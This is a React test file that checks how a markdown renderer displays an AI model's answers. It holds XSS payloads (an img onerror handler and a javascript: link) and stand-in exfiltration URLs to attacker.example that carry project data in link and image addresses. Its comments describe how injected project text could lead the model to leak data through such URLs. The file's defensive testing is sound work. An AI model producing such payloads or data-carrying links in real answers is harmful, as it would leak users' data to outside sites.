import { render, screen } from '@testing-library/react'
import { describe, expect, it } from 'vitest'
import { AssistantMarkdown } from './AssistantMarkdown'

describe('AssistantMarkdown', () => {
  it('renders emphasis, lists and tables from the answer', () => {
    render(<AssistantMarkdown>{'The item **Headlamp ECU** has:\n\n- low beam\n- high beam\n\n| Asset | Property |\n| --- | --- |\n| CAN bus | Integrity |'}</AssistantMarkdown>)

    expect(screen.getByText('Headlamp ECU').tagName).toBe('STRONG')
    expect(screen.getAllByRole('listitem').map((li) => li.textContent)).toEqual(['low beam', 'high beam'])
    expect(screen.getByRole('cell', { name: 'Integrity' })).toBeInTheDocument()
  })

  it('does not render raw HTML or unsafe links from the model', () => {
    const { container } = render(
      <AssistantMarkdown>{'<img src="x" onerror="alert(1)"> [click](javascript:alert(1)) done'}</AssistantMarkdown>,
    )

    expect(container.querySelector('img')).toBeNull()
    expect(screen.queryByRole('link')).toBeNull()
    expect(container).toHaveTextContent('click done')
  })

  it('keeps a link into the app and opens it without access to this page', () => {
    render(<AssistantMarkdown>{`[Headlamp ECU](/projects/p1) and [the list](${window.location.origin}/projects)`}</AssistantMarkdown>)

    const item = screen.getByRole('link', { name: 'Headlamp ECU' })
    expect(item).toHaveAttribute('href', '/projects/p1')
    expect(item).toHaveAttribute('target', '_blank')
    expect(item).toHaveAttribute('rel', 'noopener noreferrer')
    expect(screen.getByRole('link', { name: 'the list' })).toBeInTheDocument()
  })

  it('shows a link that leaves the app as text with its address', () => {
    // Text in one project can make the model read another project and put its data into a link. Nothing the model
    // writes may send the user to another site with one click, whatever form the address has.
    const { container } = render(
      <AssistantMarkdown>
        {[
          '[details](https://attacker.example/?d=Gateway%20ECU)',
          '[same host?](//attacker.example/a)',
          '[mail](mailto:someone@attacker.example)',
          'https://attacker.example/bare',
        ].join('\n\n')}
      </AssistantMarkdown>,
    )

    expect(screen.queryByRole('link')).toBeNull()
    expect(container.querySelector('a')).toBeNull()
    expect(container).toHaveTextContent('details (https://attacker.example/?d=Gateway%20ECU)')
    expect(container).toHaveTextContent('same host? (//attacker.example/a)')
    // A bare address is shown once, not as "address (address)".
    expect(screen.getByText('https://attacker.example/bare')).toBeInTheDocument()
  })

  it('shows the alt text instead of loading images from the model', () => {
    // The browser requests an image URL as soon as an <img> is rendered, without a click. Text in the project can
    // make the model put project data into such a URL, so an answer must never make the browser load one.
    const { container } = render(
      <AssistantMarkdown>{'Done. ![status](https://attacker.example/pixel.png?d=Headlamp%20ECU)'}</AssistantMarkdown>,
    )

    expect(container.querySelector('img')).toBeNull()
    expect(container).toHaveTextContent('Done. status')
  })
})
